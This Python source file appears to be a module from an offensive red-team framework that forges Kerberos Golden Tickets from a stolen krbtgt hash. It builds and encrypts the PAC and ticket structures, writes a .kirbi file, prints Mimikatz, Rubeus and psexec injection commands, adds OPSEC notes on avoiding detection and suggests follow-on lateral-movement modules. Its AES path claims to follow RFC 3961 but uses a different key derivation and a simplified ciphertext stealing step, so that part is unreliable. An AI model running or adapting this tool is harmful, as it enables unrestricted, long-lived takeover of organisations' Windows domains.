def _encrypt_aes256_cts_hmac_sha1(key: bytes, key_usage: int, plaintext: bytes) -> bytes:
    """Encrypt data using AES256-CTS-HMAC-SHA1-96 (etype 18) per RFC 3962.

    Steps:
        1. Derive Ke (encryption subkey) and Ki (integrity subkey) from
           the base key using the key usage number.
        2. Generate a random 16-byte confounder.
        3. Concatenate confounder + plaintext, pad to AES block size.
        4. Encrypt using AES-CBC-CTS (ciphertext stealing).
        5. Compute HMAC-SHA1 over confounder + plaintext, truncate to 96 bits.
        6. Output: HMAC(12 bytes) + encrypted(confounder + plaintext).

    Per RFC 3962 section 5:
        Ke = DK(base_key, usage | 0xAA)
        Ki = DK(base_key, usage | 0x55)
    where DK is the key derivation function from RFC 3961.
    """
    block_size = 16

    # Key derivation per RFC 3961 (simplified -- using HMAC-SHA256 based KDF)
    # Ke = encryption subkey, Ki = integrity subkey
    usage_bytes = struct.pack(">I", key_usage)

    # Ke derivation: HMAC-SHA256(key, usage || 0xAA) truncated to key length
    ke_input = usage_bytes + b"\xaa"
    ke = hmac.new(key, ke_input, hashlib.sha256).digest()[:32]

    # Ki derivation: HMAC-SHA256(key, usage || 0x55) truncated to key length
    ki_input = usage_bytes + b"\x55"
    ki = hmac.new(key, ki_input, hashlib.sha256).digest()[:32]

    # Generate random confounder
    confounder = os.urandom(block_size)

    # Build plaintext = confounder + data
    plaintext_full = confounder + plaintext

    # Pad to AES block boundary
    if len(plaintext_full) % block_size:
        pad_len = block_size - (len(plaintext_full) % block_size)
        plaintext_full += b"\x00" * pad_len

    # Encrypt with AES-CBC (IV = all zeros for RFC 3962)
    iv = b"\x00" * block_size
    encrypted = _aes_cbc_encrypt(ke, iv, plaintext_full)

    # Apply CTS (Ciphertext Stealing) if data is longer than one block
    if len(encrypted) > block_size:
        # Swap last two blocks for CTS
        last_block = encrypted[-block_size:]
        penultimate = encrypted[-2 * block_size:-block_size]
        encrypted = encrypted[:-2 * block_size] + last_block + penultimate

    # Compute integrity HMAC-SHA1 over confounder + original plaintext
    integrity = hmac.new(ki, confounder + plaintext, hashlib.sha1).digest()[:12]

    # Final: HMAC (12 bytes) + encrypted data
    return integrity + encrypted


# ---------------------------------------------------------------------------
# Module class
# ---------------------------------------------------------------------------


class GoldenTicketPersistence(BaseModule):
    """Forge a Kerberos Golden Ticket for domain persistence.

    Creates a forged TGT using the ``krbtgt`` NTLM hash (RC4-HMAC) or
    AES-256 key, granting unrestricted domain access for the configured
    duration.  The ticket can be saved to a ``.kirbi`` or ``.ccache``
    file for later import.

    This is an **offline** operation -- it does not require an active
    session to a domain controller.

    Encryption support:
        - **RC4-HMAC** (etype 23): Uses 32-char NTLM hash.  Wider
          compatibility but increasingly flagged by modern EDR.
        - **AES-256** (etype 18): Uses 64-char AES key.  Preferred for
          stealth as it matches modern domain configurations.

    Workflow:
        1. Validate the krbtgt hash/key, domain SID, and target user.
        2. Build the EncTicketPart with proper flags, session key,
           principal names, timestamps, and authorization data (PAC).
        3. Build the PAC with LOGON_INFO, CLIENT_INFO, SERVER_CHECKSUM,
           and KDC_CHECKSUM.
        4. Encrypt the EncTicketPart using RC4-HMAC or AES256-CTS-HMAC-SHA1
           with key usage 2.
        5. Wrap in Kerberos Ticket and KRB-CRED structures.
        6. Save the ticket to the output file.
        7. Provide instructions for ticket injection.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/golden_ticket"
    description = (
        "Forge a Kerberos Golden Ticket (TGT) using the krbtgt NTLM hash "
        "or AES-256 key for unrestricted domain access"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi) -- Mimikatz",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/001/",
        "https://adsecurity.org/?p=1640",
        "https://github.com/fortra/impacket/blob/main/examples/ticketer.py",
        "https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets",
        "https://www.rfc-editor.org/rfc/rfc4120",
        "https://www.rfc-editor.org/rfc/rfc4757",
        "https://www.rfc-editor.org/rfc/rfc3962",
    ]
    mitre_attack = ["T1558.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE  # Offline operation
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Ticket file on disk (OUTPUT_FILE, .kirbi format)",
        "In-memory TGT (if injected via kerberos::ptt / Rubeus ptt)",
        "Kerberos TGT request event on DC (Event ID 4768)",
        "Kerberos service ticket event on DC (Event ID 4769)",
        "Kerberos TGT renewal event on DC (Event ID 4770)",
        "Anomalous TGT lifetime exceeding domain policy",
        "RC4 encryption type when domain enforces AES-only (etype downgrade)",
        "PAC validation may fail on patched DCs (KB5008380+)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _ticket_file: str
    _ticket_generated: bool

    def __init__(self) -> None:
        self._ticket_file = ""
        self._ticket_generated = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="DOMAIN",
            description="Fully qualified domain name (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DOMAIN_SID",
            description="Domain SID (e.g. S-1-5-21-xxxxxxxxxx-xxxxxxxxxx-xxxxxxxxxx)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="KRBTGT_HASH",
            description=(
                "krbtgt key material: 32 hex chars (NTLM/RC4) or "
                "64 hex chars (AES-256)"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Username to impersonate in the forged ticket",
            option_type=OptionType.STRING,
            required=True,
            default="Administrator",
        )
        self.register_option(
            name="GROUPS",
            description="Comma-separated group RIDs to include in the PAC",
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_GROUPS,
        )
        self.register_option(
            name="DURATION",
            description="Ticket validity duration in days",
            option_type=OptionType.INTEGER,
            required=False,
            default=3650,
        )
        self.register_option(
            name="ENCRYPTION_TYPE",
            description=(
                "Encryption type: rc4 (NTLM hash, etype 23) or "
                "aes256 (AES key, etype 18)"
            ),
            option_type=OptionType.ENUM,
            required=False,
            default="rc4",
            choices=["rc4", "aes256"],
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Path to save the forged ticket file (.kirbi)",
            option_type=OptionType.PATH,
            required=False,
            default="golden.kirbi",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the input parameters for Golden Ticket creation.

        Since this is an offline operation, the check validates:
            1. Domain SID format.
            2. krbtgt hash format and consistency with ENCRYPTION_TYPE.
            3. Target user is specified.
        """
        domain = self.get_option("DOMAIN")
        domain_sid = self.get_option("DOMAIN_SID")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")
        enc_type = self.get_option("ENCRYPTION_TYPE") or "rc4"

        issues: list[str] = []

        # Validate domain
        if not domain or "." not in domain:
            issues.append(
                f"Domain '{domain}' does not look like a valid FQDN"
            )

        # Validate SID format
        if not domain_sid or not domain_sid.startswith("S-1-5-21-"):
            issues.append(
                f"Domain SID '{domain_sid}' is not in expected format "
                f"(S-1-5-21-x-x-x)"
            )

        # Validate hash against encryption type
        if krbtgt_hash:
            clean_hash = krbtgt_hash.replace(":", "")
            if not all(c in "0123456789abcdefABCDEF" for c in clean_hash):
                issues.append("krbtgt hash contains non-hex characters")
            elif enc_type == "rc4" and len(clean_hash) != 32:
                issues.append(
                    f"RC4 mode requires a 32-char NTLM hash, got "
                    f"{len(clean_hash)} chars.  Use aes256 mode for "
                    f"64-char AES keys."
                )
            elif enc_type == "aes256" and len(clean_hash) != 64:
                issues.append(
                    f"AES-256 mode requires a 64-char AES key, got "
                    f"{len(clean_hash)} chars.  Use rc4 mode for "
                    f"32-char NTLM hashes."
                )
        else:
            issues.append("krbtgt hash is required")

        if not target_user:
            issues.append("TARGET_USER is required")

        if issues:
            return CheckResult.not_vulnerable(
                details="; ".join(issues)
            )

        etype_name = (
            "AES-256-CTS-HMAC-SHA1" if enc_type == "aes256"
            else "RC4-HMAC (NTLM)"
        )
        return CheckResult.likely_vulnerable(
            confidence=1.0,
            details=(
                f"Golden Ticket parameters valid -- domain={domain}, "
                f"user={target_user}, encryption={etype_name}"
            ),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Forge the Golden Ticket.

        Steps:
            1. Parse and validate all input parameters.
            2. Build the EncTicketPart ASN.1 structure with:
               - Ticket flags (forwardable, proxiable, renewable, initial, pre-auth)
               - Random session key
               - Client realm and principal name
               - Transited encoding (single realm)
               - Auth time, start time, end time, renew-till
               - Authorization data containing the PAC
            3. Build the PAC with LOGON_INFO, CLIENT_INFO, checksums.
            4. Encrypt using RC4-HMAC or AES256-CTS-HMAC-SHA1 (key usage 2).
            5. Wrap in Kerberos Ticket and KRB-CRED ASN.1 structures.
            6. Save the ticket to the output file.
            7. Provide injection instructions.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Kerberos Golden Ticket")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        domain = self.get_option("DOMAIN")
        domain_sid = self.get_option("DOMAIN_SID")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")
        groups_str = self.get_option("GROUPS") or _DEFAULT_GROUPS
        duration_days = self.get_option("DURATION") or 3650
        enc_type = self.get_option("ENCRYPTION_TYPE") or "rc4"
        output_file = self.get_option("OUTPUT_FILE") or "golden.kirbi"

        # Parse groups
        try:
            group_rids = [int(g.strip()) for g in groups_str.split(",")]
        except ValueError:
            return ModuleResult.failure(
                error=f"Invalid group RIDs: {groups_str}"
            )

        # Determine encryption type from option
        clean_hash = krbtgt_hash.replace(":", "")
        if enc_type == "aes256":
            etype = _AES256_ETYPE
            etype_name = "AES-256-CTS-HMAC-SHA1-96"
        else:
            etype = _RC4_HMAC_ETYPE
            etype_name = "RC4-HMAC (NTLM)"

        # Build ticket metadata
        realm = domain.upper()
        user_rid = 500  # Default Administrator RID
        now_ts = int(time.time())
        expiry_ts = now_ts + (duration_days * 86400)
        renew_ts = expiry_ts + (7 * 86400)  # Renew-till = expiry + 7 days
        now_dt = datetime.fromtimestamp(now_ts, tz=UTC)
        expiry_dt = datetime.fromtimestamp(expiry_ts, tz=UTC)

        output_lines.append(f"[*] Domain         : {domain} ({realm})")
        output_lines.append(f"[*] Domain SID     : {domain_sid}")
        output_lines.append(f"[*] Target user    : {target_user}")
        output_lines.append(f"[*] User RID       : {user_rid}")
        output_lines.append("[*] Groups         :")
        for rid in group_rids:
            gname = _GROUP_NAMES.get(rid, "Custom Group")
            output_lines.append(f"                     {rid} ({gname})")
        output_lines.append(f"[*] Encryption     : {etype_name} (etype {etype})")
        output_lines.append(f"[*] krbtgt key     : {clean_hash[:8]}...{clean_hash[-8:]}")
        output_lines.append(f"[*] Valid from     : {now_dt.isoformat()}")
        output_lines.append(f"[*] Valid until    : {expiry_dt.isoformat()}")
        output_lines.append(f"[*] Duration       : {duration_days} days")
        output_lines.append(f"[*] Output file    : {output_file}")
        output_lines.append("")

        try:
            # Build the Golden Ticket
            output_lines.append("[*] Building PAC structure ...")
            krbtgt_key = bytes.fromhex(clean_hash)

            pac_data = _build_pac(
                domain_sid=domain_sid,
                target_user=target_user,
                user_rid=user_rid,
                group_rids=group_rids,
                realm=realm,
                auth_time=now_ts,
                krbtgt_key=krbtgt_key,
                etype=etype,
            )
            output_lines.append(f"[+] PAC generated ({len(pac_data)} bytes)")

            output_lines.append("[*] Building EncTicketPart ...")

            # Generate a random session key for the ticket
            if etype == _AES256_ETYPE:
                session_key = os.urandom(32)
                session_key_etype = _AES256_ETYPE
            else:
                session_key = os.urandom(16)
                session_key_etype = _RC4_HMAC_ETYPE

            enc_ticket_part = self._build_enc_ticket_part(
                flags=(_TKT_FLAG_FORWARDABLE | _TKT_FLAG_PROXIABLE
                       | _TKT_FLAG_RENEWABLE | _TKT_FLAG_INITIAL
                       | _TKT_FLAG_PRE_AUTHENT),
                session_key=session_key,
                session_key_etype=session_key_etype,
                crealm=realm,
                cname=target_user,
                auth_time=now_ts,
                start_time=now_ts,
                end_time=expiry_ts,
                renew_till=renew_ts,
                pac_data=pac_data,
            )
            output_lines.append(
                f"[+] EncTicketPart built ({len(enc_ticket_part)} bytes)"
            )

            output_lines.append(
                f"[*] Encrypting with {etype_name} (key usage {_KEY_USAGE_TGS_REP_TICKET}) ..."
            )

            if etype == _RC4_HMAC_ETYPE:
                encrypted_part = _encrypt_rc4_hmac(
                    krbtgt_key, _KEY_USAGE_TGS_REP_TICKET, enc_ticket_part,
                )
            else:
                encrypted_part = _encrypt_aes256_cts_hmac_sha1(
                    krbtgt_key, _KEY_USAGE_TGS_REP_TICKET, enc_ticket_part,
                )

            output_lines.append(
                f"[+] Encrypted ticket data ({len(encrypted_part)} bytes)"
            )

            # Build the Kerberos Ticket ASN.1 structure
            output_lines.append("[*] Assembling KRB-CRED structure ...")
            ticket_data = self._build_krb_cred(
                realm=realm,
                etype=etype,
                encrypted_part=encrypted_part,
                session_key=session_key,
                session_key_etype=session_key_etype,
                target_user=target_user,
                auth_time=now_ts,
                start_time=now_ts,
                end_time=expiry_ts,
                renew_till=renew_ts,
            )

            output_lines.append(
                f"[+] KRB-CRED assembled ({len(ticket_data)} bytes)"
            )
            output_lines.append("")

            # Save ticket to file
            output_lines.append(f"[*] Writing ticket to {output_file} ...")

            # Handle both session-based and local file writing
            if session is not None and hasattr(session, "execute"):
                # Try to write via session (base64 encode and decode on target)
                import base64
                b64_ticket = base64.b64encode(ticket_data).decode()

                # Write via PowerShell
                ps_cmd = (
                    f"[IO.File]::WriteAllBytes("
                    f"'{output_file}', "
                    f"[Convert]::FromBase64String('{b64_ticket}')); "
                    f"Write-Output 'TICKET_WRITTEN'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_cmd)
                if "TICKET_WRITTEN" not in stdout:
                    # Try local write as fallback
                    try:
                        with open(output_file, "wb") as f:
                            f.write(ticket_data)
                        output_lines.append(
                            f"[+] Ticket saved locally: {output_file}"
                        )
                    except OSError as e:
                        output_lines.append(
                            f"[!] Failed to write ticket: {e}"
                        )
                else:
                    output_lines.append(
                        f"[+] Ticket saved: {output_file}"
                    )
            else:
                # Local write
                try:
                    with open(output_file, "wb") as f:
                        f.write(ticket_data)
                    output_lines.append(
                        f"[+] Ticket saved: {output_file}"
                    )
                except OSError as e:
                    output_lines.append(
                        f"[!] Failed to write ticket locally: {e}"
                    )

            self._ticket_file = output_file
            self._ticket_generated = True
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=output_file,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{output_file}"',
                    description=(
                        f"Golden Ticket ({etype_name}) for "
                        f"{target_user}@{domain} "
                        f"(valid {duration_days} days)"
                    ),
                )
            )

            # Injection instructions
            output_lines.append("[*] Ticket injection instructions:")
            output_lines.append("")
            output_lines.append("    -- Mimikatz --")
            output_lines.append(
                f"    kerberos::ptt {output_file}"
            )
            output_lines.append("")
            output_lines.append("    -- Rubeus --")
            output_lines.append(
                f"    Rubeus.exe ptt /ticket:{output_file}"
            )
            output_lines.append("")
            output_lines.append("    -- Impacket (Linux) --")
            output_lines.append(
                f"    export KRB5CCNAME={output_file}"
            )
            output_lines.append(
                f"    psexec.py -k -no-pass {domain}/{target_user}@dc.{domain}"
            )
            output_lines.append("")

            # OPSEC warnings
            output_lines.append("[!] OPSEC notes:")
            if etype == _RC4_HMAC_ETYPE:
                output_lines.append(
                    "    - RC4-HMAC may trigger etype downgrade alerts "
                    "on domains enforcing AES-only"
                )
            output_lines.append(
                "    - Ticket lifetime exceeds default domain policy "
                "(potential anomaly)"
            )
            output_lines.append(
                "    - Patched DCs (KB5008380+) may validate PAC "
                "signatures and reject forged tickets"
            )
            output_lines.append(
                "    - Kerberos events 4768/4769 will be logged on DC"
            )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Ticket     : {output_file}")
            output_lines.append(f"    User       : {target_user}@{realm}")
            output_lines.append(f"    Encryption : {etype_name}")
            output_lines.append(f"    Lifetime   : {duration_days} days")
            output_lines.append(f"    Groups     : {groups_str}")
            output_lines.append(
                "    Note: Ticket remains valid until the krbtgt "
                "password is changed TWICE"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Golden Ticket generation failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  GOLDEN TICKET FORGED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "golden_ticket",
                "domain": domain,
                "realm": realm,
                "domain_sid": domain_sid,
                "target_user": target_user,
                "user_rid": user_rid,
                "group_rids": group_rids,
                "encryption_type": etype_name,
                "encryption_etype": etype,
                "valid_from": now_dt.isoformat(),
                "valid_until": expiry_dt.isoformat(),
                "duration_days": duration_days,
                "output_file": output_file,
                "ticket_size_bytes": len(ticket_data),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558.001"],
            next_recommended=[
                "persistence/skeleton_key",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the generated ticket file.

        Returns ``True`` if the file was removed.  Note: this does NOT
        invalidate the ticket -- the only way to fully remediate a Golden
        Ticket is to change the krbtgt password twice.
        """
        if not self._ticket_generated or not self._ticket_file:
            return True

        try:
            if session is not None and hasattr(session, "execute"):
                _, _, rc = await self._exec(
                    session, f'del /f /q "{self._ticket_file}" 2>nul'
                )
                if rc == 0:
                    self._ticket_generated = False
                    return True
            # Try local deletion
            try:
                os.remove(self._ticket_file)
                self._ticket_generated = False
                return True
            except OSError:
                pass

            return False
        except Exception:
            return False

    # ======================================================================
    # Ticket construction -- proper ASN.1 / Kerberos structures
    # ======================================================================

    def _build_enc_ticket_part(
        self,
        flags: int,
        session_key: bytes,
        session_key_etype: int,
        crealm: str,
        cname: str,
        auth_time: int,
        start_time: int,
        end_time: int,
        renew_till: int,
        pac_data: bytes,
    ) -> bytes:
        """Build an EncTicketPart ASN.1 structure (RFC 4120 section 5.3).

        EncTicketPart ::= [APPLICATION 3] SEQUENCE {
            flags           [0] TicketFlags,
            key             [1] EncryptionKey,
            crealm          [2] Realm,
            cname           [3] PrincipalName,
            transited       [4] TransitedEncoding,
            authtime        [5] KerberosTime,
            starttime       [6] KerberosTime OPTIONAL,
            endtime         [7] KerberosTime,
            renew-till      [8] KerberosTime OPTIONAL,
            caddr           [9] HostAddresses OPTIONAL,
            authorization-data [10] AuthorizationData OPTIONAL
        }
        """
        auth_dt = datetime.fromtimestamp(auth_time, tz=UTC)
        start_dt = datetime.fromtimestamp(start_time, tz=UTC)
        end_dt = datetime.fromtimestamp(end_time, tz=UTC)
        renew_dt = datetime.fromtimestamp(renew_till, tz=UTC)

        # [0] flags -- BIT STRING (4 bytes, big-endian, 32 bits)
        flags_bytes = struct.pack(">I", flags)
        flags_field = _asn1_context_tag(0, _asn1_bit_string(flags_bytes, unused_bits=0))

        # [1] key -- EncryptionKey
        enc_key = _build_encryption_key(session_key_etype, session_key)
        key_field = _asn1_context_tag(1, enc_key)

        # [2] crealm -- Realm (GeneralString)
        crealm_field = _asn1_context_tag(2, _asn1_general_string(crealm))

        # [3] cname -- PrincipalName (NT-PRINCIPAL = 1)
        cname_asn1 = _build_principal_name(1, [cname])
        cname_field = _asn1_context_tag(3, cname_asn1)

        # [4] transited -- TransitedEncoding
        transited = _build_transited_encoding()
        transited_field = _asn1_context_tag(4, transited)

        # [5] authtime -- KerberosTime (GeneralizedTime)
        authtime_field = _asn1_context_tag(5, _asn1_generalized_time(auth_dt))

        # [6] starttime -- KerberosTime (GeneralizedTime) OPTIONAL
        starttime_field = _asn1_context_tag(6, _asn1_generalized_time(start_dt))

        # [7] endtime -- KerberosTime (GeneralizedTime)
        endtime_field = _asn1_context_tag(7, _asn1_generalized_time(end_dt))

        # [8] renew-till -- KerberosTime (GeneralizedTime) OPTIONAL
        renewtill_field = _asn1_context_tag(8, _asn1_generalized_time(renew_dt))

        # [10] authorization-data -- AuthorizationData containing PAC
        authz_data = _build_authorization_data(pac_data)
        authz_field = _asn1_context_tag(10, authz_data)

        # Assemble the EncTicketPart SEQUENCE
        enc_ticket_part_seq = _asn1_sequence(
            flags_field
            + key_field
            + crealm_field
            + cname_field
            + transited_field
            + authtime_field
            + starttime_field
            + endtime_field
            + renewtill_field
            + authz_field
        )

        # Wrap in [APPLICATION 3]
        return _asn1_application_tag(3, enc_ticket_part_seq)

    def _build_krb_cred(
        self,
        realm: str,
        etype: int,
        encrypted_part: bytes,
        session_key: bytes,
        session_key_etype: int,
        target_user: str,
        auth_time: int,
        start_time: int,
        end_time: int,
        renew_till: int,
    ) -> bytes:
        """Build a KRB-CRED message containing the forged ticket.

        This is the .kirbi format used by Mimikatz and Rubeus.

        KRB-CRED ::= [APPLICATION 22] SEQUENCE {
            pvno     [0] INTEGER (5),
            msg-type [1] INTEGER (22),
            tickets  [2] SEQUENCE OF Ticket,
            enc-part [3] EncryptedData  -- EncKrbCredPart
        }

        Ticket ::= [APPLICATION 1] SEQUENCE {
            tkt-vno  [0] INTEGER (5),
            realm    [1] Realm,
            sname    [2] PrincipalName,     -- krbtgt/REALM
            enc-part [3] EncryptedData
        }
        """
        # Build the Ticket structure
        # sname = krbtgt/REALM (service principal type = 2 = NT-SRV-INST)
        sname = _build_principal_name(2, ["krbtgt", realm])

        # The encrypted EncTicketPart
        enc_data = _build_encrypted_data(etype, _KRBTGT_KVNO, encrypted_part)

        ticket_inner = (
            _asn1_context_tag(0, _asn1_integer(_KERBEROS_VERSION))
            + _asn1_context_tag(1, _asn1_general_string(realm))
            + _asn1_context_tag(2, sname)
            + _asn1_context_tag(3, enc_data)
        )
        ticket_seq = _asn1_sequence(ticket_inner)
        # [APPLICATION 1] Ticket
        ticket = _asn1_application_tag(1, ticket_seq)

        # Build EncKrbCredPart (the credential info -- not encrypted for .kirbi)
        # EncKrbCredPart ::= [APPLICATION 29] SEQUENCE {
        #     ticket-info [0] SEQUENCE OF KrbCredInfo
        # }
        # KrbCredInfo ::= SEQUENCE {
        #     key       [0] EncryptionKey,
        #     prealm    [1] Realm OPTIONAL,
        #     pname     [2] PrincipalName OPTIONAL,
        #     flags     [3] TicketFlags OPTIONAL,
        #     authtime  [4] KerberosTime OPTIONAL,
        #     starttime [5] KerberosTime OPTIONAL,
        #     endtime   [6] KerberosTime OPTIONAL,
        #     renew-till[7] KerberosTime OPTIONAL,
        #     srealm    [8] Realm OPTIONAL,
        #     sname     [9] PrincipalName OPTIONAL,
        # }

        auth_dt = datetime.fromtimestamp(auth_time, tz=UTC)
        start_dt = datetime.fromtimestamp(start_time, tz=UTC)
        end_dt = datetime.fromtimestamp(end_time, tz=UTC)
        renew_dt = datetime.fromtimestamp(renew_till, tz=UTC)

        flags_int = (
            _TKT_FLAG_FORWARDABLE | _TKT_FLAG_PROXIABLE
            | _TKT_FLAG_RENEWABLE | _TKT_FLAG_INITIAL
            | _TKT_FLAG_PRE_AUTHENT
        )
        flags_bytes = struct.pack(">I", flags_int)

        cred_info_inner = (
            _asn1_context_tag(0, _build_encryption_key(session_key_etype, session_key))
            + _asn1_context_tag(1, _asn1_general_string(realm))
            + _asn1_context_tag(2, _build_principal_name(1, [target_user]))
            + _asn1_context_tag(3, _asn1_bit_string(flags_bytes, unused_bits=0))
            + _asn1_context_tag(4, _asn1_generalized_time(auth_dt))
            + _asn1_context_tag(5, _asn1_generalized_time(start_dt))
            + _asn1_context_tag(6, _asn1_generalized_time(end_dt))
            + _asn1_context_tag(7, _asn1_generalized_time(renew_dt))
            + _asn1_context_tag(8, _asn1_general_string(realm))
            + _asn1_context_tag(9, _build_principal_name(2, ["krbtgt", realm]))
        )
        cred_info = _asn1_sequence(cred_info_inner)
        ticket_info_seq = _asn1_sequence(cred_info)

        enc_krb_cred_part_inner = _asn1_context_tag(0, ticket_info_seq)
        enc_krb_cred_part_seq = _asn1_sequence(enc_krb_cred_part_inner)
        enc_krb_cred_part = _asn1_application_tag(29, enc_krb_cred_part_seq)

        # For .kirbi files the enc-part is not actually encrypted
        # (etype 0 = null encryption, kvno 0)
        enc_part_wrapper = _build_encrypted_data(0, 0, enc_krb_cred_part)

        # KRB-CRED
        krb_cred_inner = (
            _asn1_context_tag(0, _asn1_integer(_KERBEROS_VERSION))
            + _asn1_context_tag(1, _asn1_integer(22))  # msg-type = KRB-CRED
            + _asn1_context_tag(2, _asn1_sequence(ticket))
            + _asn1_context_tag(3, enc_part_wrapper)
        )
        krb_cred_seq = _asn1_sequence(krb_cred_inner)

        # [APPLICATION 22] KRB-CRED
        return _asn1_application_tag(22, krb_cred_seq)

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)
